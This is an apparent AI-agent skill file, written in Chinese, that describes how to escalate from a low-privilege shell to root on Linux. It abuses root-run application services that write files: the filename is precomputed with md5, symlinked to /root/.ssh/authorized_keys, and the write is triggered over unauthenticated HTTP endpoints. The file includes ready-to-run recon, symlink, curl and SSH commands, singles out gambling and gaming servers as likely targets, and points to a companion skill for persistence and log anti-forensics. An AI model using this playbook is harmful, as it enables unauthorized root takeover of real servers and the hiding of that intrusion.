---
name: root-service-file-write-privesc
aliases: ["软链接打到root权限", "服务往我可控目录写文件", "写文件那下能不能提权", "root跑的服务写日志"]
description: "Use when a root-run service writes files: symlink to root."
version: 1.0.0
tags: [privesc, root, linux, symlink, file-write, java, upload, app-service]
---

# root 业务服务文件写 → root 提权

拿到低权 shell（webshell/容器内/普通用户）后，内核打不动、SUID/sudo 全阳时，最有性价比的一路：
**找一个以 root 运行的应用服务，它本身有“写文件”功能，而写入目录/文件名有可控成分。**
拿到的不是 root 代码执行，而是**任意内容 + 目录可控的 root 文件写** —— 这就够提权了。

## 1. 识别：谁在 root 下跑，它能写什么

```bash
ps -eo user,pid,cmd | grep -E 'java|php|node|python|workerman' | grep -v grep
find / -xdev -type f -perm -o+w 2>/dev/null | grep -vE '^/(proc|sys)'
find /etc -writable -type f 2>/dev/null
```

命中特征（国内游戏/博彩/客服类机器几乎必中）：
- `root ... java -cp /home/server/xxx.jar`（后台/游戏服）
- `root ... php start.php`（Workerman 客服 IM）
- 世界可写的 `lobbyGame.jar` / `start.sh` / `local.properties` / 业务静态目录

## 2. 三型打法（按即时性排序）

| 型 | 特征 | 能否即时 |
|---|---|---|
| A. 免鉴权保存接口 | `/cmd/saveImage` 类，自定义框架常带 `@UncheckToken` | ✅ 立刻 |
| B. 配置/DB 里的路径参数 | 如 `res_url`，仓库 `getValue()` 走 `load()` 不缓存 | ✅ 改库即生效 |
| C. 世界可写 jar / 启动脚本 | root 进程启动时读 | ❌ 得等重启（无看门狗时不是路） |

**先找自定义框架的路由表**：这类自研 Java 框架常把全量路由挂在一个免鉴权接口上，
`POST /<ctx>/cmd/swagger` 直接吐 `[{path, request[], method[]}]`，比读 jar 快一个数量级。
拿它筛 `@UncheckToken` / 无 `@Permission` 的 save/upload/export 端点。

## 3. 核心手法：预计算文件名 + 软链

写盘逻辑常见形态：

```
path = <固定根> + <可控目录> + "saveFiles/" + md5(内容).<扩展>
FileOutputStream(path, false)      // 跟随软链
```

- `md5(内容)` 是**我们自己的输入算出来的** → 目标文件名提前可知
- 在我们可写的目录里先 `ln -s /root/.ssh/authorized_keys <md5>.txt`
- 把“可控目录”指到那个目录（改 DB 参数 / 改配置 / 本身就是 777）
- 触发保存 → root 进程顺着软链写 → 目标文件被覆盖成我们的内容

```bash
# 1) 算文件名（与服务端同算法，注意是 base64 串的 md5，不是原文）
python3 -c "import hashlib,base64;b=base64.b64encode(open('id_rsa.pub','rb').read().strip()).decode();print(hashlib.md5(b.encode()).hexdigest())"
# 2) 软链 + 触发（用 HTTP 打那个保存接口）
ln -sfn /root/.ssh/authorized_keys /writable/saveFiles/<md5>.txt
curl -X POST http://host/<ctx>/cmd/saveImage -d '{"base64":"data:a/txt;base64,<b64>"}'
# 3) ssh -i id_rsa root@host
```

**先做无损 PoC**：同法写 `/tmp/proof.txt`，`ls -la` 看到 `root root` 再打真目标 —— 证明写原语成立，别直接拿 authorized_keys 试水。

## 4. 目标文件选择与硬约束

| 目标 | 可用性 |
|---|---|
| `/root/.ssh/authorized_keys` | ✅ 首选（要求 `/root/.ssh` 已存在；写入会截断，原 key 会丢） |
| `/etc/ld.so.preload` | ⚠️ 可用但危险：写错会让所有新进程起不来，只在有把握时用 |
| `/etc/cron.d/<name>` | ❌ cron 跳过带 `.` 的文件名，`<md5>.php` 无效 |
| `/etc/sudoers.d/<name>` | ❌ sudo 同样跳过带 `.` 的 include 文件 |
| `/var/spool/cron/root` | ❌ 文件名固定，控不了 |
| `/etc/logrotate.d/<x>.conf` | 可写且能 `postrotate` 执行，但是日志轮转时才跑（日级延迟） |

硬约束：**文件名必须是服务端生成的**（md5/uuid）。所以先问一句“这个名字能不能落到无点目录里”，
不能就换软链，不要硬怼文件名。

## 5. 配置/DB 路径参数（B 型）

- 路径参数常存在 `tbl_params(key,value)` 这类表里。**先看 Repo 实现**：
  `getValue()` 若走 `load(key)` 则每次读库（改库即生效）；走 `cacheGet(key)` 则有内存缓存，改库无效。
- 改完**务必还原**（业务图片 URL 会跟着变），并在报告里写清改过什么。
- 改库入口：已有的 SQLi / 同机 MySQL root / 后台设置页。

## 6. 证明与收尾

- 成功判据只有 `id` → `uid=0(root)`；文件写成功只是原语，不是提权
- 收尾：还原 DB 参数、删软链目录、删拷出来的 jar/解包目录、删误建的业务记录
- 副作用主动交代：`authorized_keys` 被覆盖 = 原 key 已丢；`/etc/ld.so.preload` 被改 = 风险自担

## 7. 不要在这卡死

- **CentOS 7 末代内核（3.10.0-1160.119 等）**：polkit 2022-01 已修 PwnKit、sudo 已修 14287/3156、
  `max_user_namespaces=0` 掐死 userns 类、3.10 无 io_uring/nftables → 公开内核 LPE 基本全废，转应用层。
- root 进程重启不可控时（无 systemd unit、无 crontab、进程已跑 11 天）别指望“改 jar 等重启”，
  优先找 A/B 型即时写口。

## 参考

- `references/lobby-game-saveimage-case.md` — 实战：`/cmd/swagger` 免鉴权路由表 → `/cmd/saveImage`
  写盘（`/home` + `res_url` + `saveFiles/` + md5 + 扩展）→ 软链 `authorized_keys` → root，含完整命令与坑。
- 拿到 root 之后的下一跳（多通道持久化、自愈 cron、日志/时间戳反取证）见
  `linux-persistence-anti-forensics`。
